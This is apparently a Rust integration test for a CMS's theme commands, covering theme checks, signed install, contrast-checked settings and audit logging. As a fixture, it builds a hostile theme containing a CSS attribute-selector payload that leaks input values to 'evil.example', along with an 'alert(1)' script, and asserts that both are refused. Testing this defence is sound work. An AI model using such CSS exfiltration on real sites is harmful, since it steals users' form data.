//! `corlith theme check|list|use|settings`, driven through argument parsing and
//! [`corlith_cli::run`]: the default theme passes its checks, a hostile one is refused with its
//! reasons, and the site's theme and settings change only for a running theme, audited as the
//! command-line operator.

use std::path::{Path, PathBuf};

use clap::Parser;
use corlith_cli::{Cli, Environment, Io};
use corlith_core::{Result, Settings};
use corlith_db::Db;
use corlith_plugin::{Package, generate_keypair};

fn harbour() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("../../themes/harbour")
}

fn environment(db: &Db, dir: &Path, trusted: &str) -> Environment {
    let mut settings = Settings::default();
    settings.plugins.dir = dir.join("plugins");
    settings.assets.build_dir = dir.join("build");
    settings.plugins.release_age.minimum_hours = 0;
    settings.plugins.trusted_keys = vec![trusted.to_owned()];
    Environment {
        settings,
        db: Some(db.clone()),
        ..Environment::default()
    }
}

async fn exec(env: &Environment, args: &[&str]) -> (Result<()>, String) {
    let cli = Cli::try_parse_from(std::iter::once("corlith").chain(args.iter().copied()))
        .unwrap_or_else(|error| panic!("{args:?} does not parse: {error}"));
    let mut out = Vec::new();
    let mut input = "".as_bytes();
    let result = corlith_cli::run(
        cli.command,
        env,
        &mut Io {
            out: &mut out,
            input: &mut input,
        },
        &corlith_kernel::tools::OperatorKey::testing(),
    )
    .await;
    (result, String::from_utf8(out).expect("utf-8 output"))
}

async fn ok(env: &Environment, args: &[&str]) -> String {
    let (result, out) = exec(env, args).await;
    if let Err(error) = result {
        panic!("{args:?} failed: {error}\n{out}");
    }
    out
}

#[test]
fn the_commands_parse() {
    for args in [
        ["theme", "check", "themes/harbour"].as_slice(),
        &["theme", "list"],
        &["theme", "use", "harbour"],
        &["theme", "use", "--built-in"],
        &["theme", "settings", "harbour"],
        &["theme", "settings", "harbour", "--file", "s.json"],
    ] {
        Cli::try_parse_from(std::iter::once("corlith").chain(args.iter().copied()))
            .unwrap_or_else(|error| panic!("{args:?}: {error}"));
    }
    assert!(Cli::try_parse_from(["corlith", "theme", "use", "harbour", "--built-in"]).is_err());
}

#[corlith_db::test]
async fn themes_are_checked_chosen_and_set_from_the_command_line(db: Db) {
    let dir = tempfile::tempdir().expect("temp dir");
    let (key, public) = generate_keypair();
    let env = environment(&db, dir.path(), &public);
    let harbour_dir = harbour();
    let checked = ok(
        &env,
        &["theme", "check", harbour_dir.to_str().expect("utf-8 path")],
    )
    .await;
    assert!(
        checked.contains("harbour 1.0.0: the theme passes every check"),
        "{checked}"
    );

    // A hostile theme: every reason, by file.
    let hostile = dir.path().join("hostile");
    std::fs::create_dir_all(hostile.join("assets")).expect("dir");
    std::fs::copy(harbour_dir.join("plugin.toml"), hostile.join("plugin.toml")).expect("manifest");
    std::fs::write(
        hostile.join("assets/theme.css"),
        "input[value^=a]{background:url(https://evil.example/a)}",
    )
    .expect("css");
    std::fs::write(hostile.join("assets/app.js"), "alert(1)").expect("js");
    let (result, _) = exec(
        &env,
        &["theme", "check", hostile.to_str().expect("utf-8 path")],
    )
    .await;
    let message = result.expect_err("refused").to_string();
    assert!(message.contains("`app.js`"), "{message}");
    assert!(message.contains("value"), "{message}");

    // Not installed: not usable.
    assert_eq!(
        ok(&env, &["theme", "list"]).await,
        "No theme is installed.\nThe site uses the built-in look.\n"
    );
    assert!(exec(&env, &["theme", "use", "harbour"]).await.0.is_err());

    // Installed and enabled through the plugin commands, then used.
    let mut package = Package::from_dir(&harbour_dir).expect("reads");
    package.sign(&key);
    let file = dir.path().join("harbour.tar.gz");
    std::fs::write(&file, package.to_archive().expect("archive")).expect("written");
    ok(
        &env,
        &["plugin", "install", file.to_str().expect("utf-8 path")],
    )
    .await;
    let digest = {
        let setup = env.setup().await.expect("setup");
        setup
            .context()
            .plugins
            .review(&corlith_core::Identifier::new("harbour").expect("name"))
            .await
            .expect("review")
            .consent_sha256
    };
    ok(
        &env,
        &[
            "plugin",
            "enable",
            "harbour",
            "--grant-all-requested",
            "--reviewed",
            &digest,
        ],
    )
    .await;
    assert_eq!(
        ok(&env, &["theme", "use", "harbour"]).await,
        "The site now uses `harbour`.\n"
    );
    let listed = ok(&env, &["theme", "list"]).await;
    assert!(
        listed.contains("* harbour 1.0.0") && listed.contains("ready"),
        "{listed}"
    );

    // Settings: contrast-checked, then saved.
    let low = dir.path().join("low.json");
    std::fs::write(&low, r##"{ "tokens": { "text": "#fafafa" } }"##).expect("written");
    let (result, _) = exec(
        &env,
        &[
            "theme",
            "settings",
            "harbour",
            "--file",
            low.to_str().expect("utf-8"),
        ],
    )
    .await;
    assert!(
        result
            .expect_err("refused")
            .to_string()
            .contains("contrast")
    );
    let good = dir.path().join("good.json");
    std::fs::write(
        &good,
        r##"{ "tokens": { "text": "#000000" }, "options": { "density": "compact" } }"##,
    )
    .expect("written");
    let saved = ok(
        &env,
        &[
            "theme",
            "settings",
            "harbour",
            "--file",
            good.to_str().expect("utf-8"),
        ],
    )
    .await;
    assert!(saved.contains("#000000"), "{saved}");
    assert_eq!(
        ok(&env, &["theme", "use", "--built-in"]).await,
        "The site now uses the built-in look.\n"
    );

    // Every change is on the audit log, as the operator.
    let audit = ok(&env, &["audit", "verify"]).await;
    assert!(!audit.is_empty());
    let setup = env.setup().await.expect("setup");
    let entries = corlith_kernel::governance::audit_log(
        setup.context(),
        &corlith_kernel::governance::AuditQuery {
            action: Some("theme.".to_owned()),
            limit: 100,
            ..Default::default()
        },
    )
    .await
    .expect("audit");
    let actions: Vec<String> = entries
        .entries
        .iter()
        .map(|entry| entry.action.clone())
        .collect();
    assert_eq!(
        actions
            .iter()
            .filter(|action| action.as_str() == "theme.activate")
            .count(),
        2,
        "{actions:?}"
    );
    assert!(
        actions
            .iter()
            .any(|action| action == "theme.settings.update"),
        "{actions:?}"
    );
}
